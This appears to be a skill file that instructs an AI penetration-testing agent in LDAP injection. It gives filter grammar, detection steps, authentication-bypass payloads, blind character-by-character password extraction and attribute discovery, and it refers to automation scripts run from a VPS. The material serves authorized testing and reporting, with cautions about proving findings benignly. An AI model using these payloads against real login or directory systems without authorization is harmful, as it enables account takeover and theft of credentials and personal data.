---
name: ldap_injection
description: LDAP Injection — untrusted input concatenated into an LDAP search filter (RFC 4515) so the attacker changes the filter's logic/structure. Covers the filter grammar, detection (special-char probing + server quirks), authentication bypass via always-true filter injection, blind boolean extraction (char-by-char with the * wildcard, and the without-* octetStringOrderingMatch technique on userPassword), valid-attribute discovery, and the browser-driven testing model (payloads go into login/search forms). Organized from HackTricks + PayloadsAllTheThings.
---

# LDAP Injection

The app builds an **LDAP search filter** from user input without escaping the filter
metacharacters — `( ) & | ! = * \` and NUL — so the attacker rewrites the filter's **logic or
structure**. Classic impact: **authentication bypass** (inject an always-true filter) and **blind
data extraction** (turn the filter into a boolean oracle and read attribute values char-by-char,
including password hashes). Directory-backed apps (corporate SSO / AD, address books, "people
search") are the prime hosts.

## 1. Where to hunt (recon signals)

- **Login forms** backed by a directory (AD/LDAP SSO, intranet portals, VPN/webmail admin panels).
- **User / group / people search**, address book, org chart, "find a colleague", printer/asset lookup.
- Any param that becomes a directory filter: `search`, `user`, `uid`, `cn`, `mail`, `group`, `dn`.
- Infra tells recon flags: LDAP ports **389 / 636 / 3268 / 3269** in scope, `phpLDAPadmin`
  (`intitle:"phpLDAPadmin" inurl:cmd.php`), Active Directory / FreeIPA / OpenLDAP fingerprints.

## 2. Filter grammar (RFC 4515) — the mental model

```
Filter     = ( filtercomp )
filtercomp = and / or / not / item
and = & filterlist      or = | filterlist      not = ! filter
item = simple / present / substring
simple    = attr filtertype assertionvalue      filtertype = '=' / '~=' / '>=' / '<='
present   = attr = *                              substring = attr '=' [initial] * [final]
```
Key facts you weaponize: filters are **prefix/Polish** (`(&(a=1)(b=2))`), `*` is the **wildcard**,
`(&)` is **absolute TRUE**, `(|)` is **absolute FALSE**, and a filter must **start with `&` or `|`**.
**Send only one valid filter** — malformed filters throw errors, not results.

**Server quirks (matter for multi-filter payloads):**
- **OpenLDAP** — if two filters arrive, only the **first** executes → `*)(...))(&(...` style works.
- **ADAM / Microsoft LDS** — two filters **error out**.
- **SunOne Directory Server 5.0** — executes **both**.
Craft so the part you control becomes the first, complete filter, e.g. injecting
`*)(ObjectClass=*))(&(objectClass=void` into `(&(objectClass=VALUE1)(type=Epson*))` makes
`(&(objectClass=*)(ObjectClass=*))` the executed filter.

## 3. Detection

Enter each metachar **alone** into the target field and watch for a state change (error page,
different result count, login accepted/rejected): `*`, `(`, `)`, `|`, `&`, `\`, `\00`/`%00`. A raw `(`
or `)` that changes behavior or errors = the input reaches the filter unescaped. Then confirm with a
**boolean pair** (§5) — one payload that forces TRUE and one that forces FALSE producing *different*
responses is the real proof, not a lone error. Because most surfaces are **forms**, drive this through
the browser (§7).

## 4. Authentication bypass

Inject an always-true condition so the credential check is neutralized. Payloads (full set in
`payloads/auth_bypass.txt`), shown as `input → resulting filter`:
```
user=*  pass=*                    -> (&(user=*)(password=*))            # both wildcards match
user=*)(&                         -> (&(user=*)(&)(password=...))       # (&) = TRUE
user=admin)(!(&(|  pass=any))     -> (&(uid=admin)(!(&(|)(webpassword=any))))  # (|)=FALSE, !FALSE=TRUE -> logs in as admin
user=*)(uid=*))(|(uid=*  pass=x   -> (&(uid=*)(uid=*))(|(uid=*)(userPassword=...))
user=admin)(!(&(1=0   pass=q))    -> (&(uid=admin)(!(&(1=0)(userPassword=q))))
```
The `)(!(&(|` shape is the workhorse: it closes the username predicate, then `!` a FALSE group, which
is TRUE — so the app authenticates the named user without a valid password. LDAP stores passwords in
many schemes (clear/md5/smd5/sha/crypt), so *what* you put in the password field usually doesn't
matter — the **filter logic** is what you're bending.

## 5. Blind LDAP Injection (boolean oracle → data extraction)

Force TRUE vs FALSE responses to confirm blindness, then walk values with the `*` wildcard:
```
TRUE : *)(objectClass=*))(&objectClass=void      -> (&(objectClass=*)(objectClass=*))(&objectClass=void)(...)   # data shown
FALSE: void)(objectClass=void))(&objectClass=void -> (&(objectClass=void)(objectClass=void))(&objectClass=void)(...)  # nothing shown
```
**Char-by-char dump** — prefix-match with `*` and binary/linear-search each position:
```
(&(sn=administrator)(password=*))    : OK      # attribute present
(&(sn=administrator)(password=A*))   : KO
(&(sn=administrator)(password=M*))   : OK      # first char = M
(&(sn=administrator)(password=MA*))  : KO ...  # extend prefix until full value
```
`scripts/ldap_blind_dump.py` automates this (configurable URL, params, oracle string, proxy).

**Special blind without `*`** — when `*` is filtered, compare the **userPassword** OCTET STRING
bit-by-bit via the matching rule **`octetStringOrderingMatch` (OID 2.5.13.18)**:
```
userPassword:2.5.13.18:=\xx        # \xx is one byte — >=/<= style ordering leaks the value byte by byte
userPassword:2.5.13.18:=\xx\xx
```
Same idea, no wildcard needed (see `payloads/blind_oracles.txt` and the without-`*` mode in the dump
script).

## 6. Discover valid attributes (widen the extraction)

Before dumping, brute the attribute names — inject `*)(ATTRIBUTE=*` for each candidate and keep the
ones that return TRUE. Default/high-value attributes (full list in `wordlists/ldap_attributes.txt`):
`userPassword sn cn name mail givenName commonName objectClass uid ou telephoneNumber`. Script:
`scripts/ldap_field_discover.py`.

## 7. Browser-driven testing (this class enters data into forms)

Most LDAP-injection surfaces are **HTML login/search forms**, so the agent inputs payloads through a
**real browser** via `agent-browser` (launched with `--proxy http://127.0.0.1:8080
--ignore-https-errors` so its traffic lands in Burp), not a
hand-built HTTP request. Why the browser:
- the app's **real client-side flow** runs (CSRF tokens, hidden fields, JS that assembles the request,
  the actual form encoding) — a raw `curl` often misses a field and just errors;
- **session/redirect** handling after a successful auth bypass is visible (you *see* you're logged in);
- the **boolean oracle** (result shown vs not, error vs normal page) is a rendered-page difference the
  browser reads directly.
For a **direct GET/POST parameter** (a search API that isn't behind a form), plain `curl`/scripts are
fine and faster — and the blind-extraction loops (`scripts/`) run over HTTP for speed, **on the VPS**
for volume. Rule of thumb: **confirm/interact through the browser, brute-force over HTTP**.

## Validation & false positives

- **Error ≠ vulnerability.** A 500 from a stray `(` only proves input reaches the filter. The finding
  is a **boolean oracle** (matched TRUE/FALSE pair with different responses) or a **realized bypass**
  (you're authenticated / you extracted a real attribute value).
- **Prove benignly** — for auth bypass, log into a **test/low-value** account you're authorized to
  reach; for extraction, pull a **non-sensitive** attribute (or a few chars of one) as proof, don't
  exfiltrate real users' passwords at scale. Get go-ahead before dumping credentials.
- Distinguish LDAP injection from a normal "no results" — the response delta must track the **filter
  logic** you injected, reproducibly.

## Reporting Notes

Give the exact field/parameter, the injected payload, the **resulting filter** (reconstructed), and
the proof: authenticated session screenshot or the boolean-oracle response pair / extracted value.
Note the directory product if known (OpenLDAP/AD/LDS — it changes multi-filter behavior). Impact:
auth bypass → account/admin access; blind extraction → credential/PII disclosure. CWE-90.

---

Supporting files:
- `payloads/auth_bypass.txt` — login-bypass injections (`input -> resulting filter`)
- `payloads/blind_oracles.txt` — TRUE/FALSE oracle payloads + `octetStringOrderingMatch` (no-`*`) form
- `wordlists/ldap_attributes.txt` — default/high-value LDAP attribute names for field discovery
- `scripts/ldap_field_discover.py` — brute valid attributes via `*)(attr=*` TRUE oracle
- `scripts/ldap_blind_dump.py` — char-by-char blind extraction (wildcard mode + no-`*` OID mode)

`ldap-injection-agent` reads this file first, then these directories. Enter payloads through
`agent-browser` for form surfaces; brute/extract over HTTP on the VPS. Never dump real credentials at
scale without authorization.
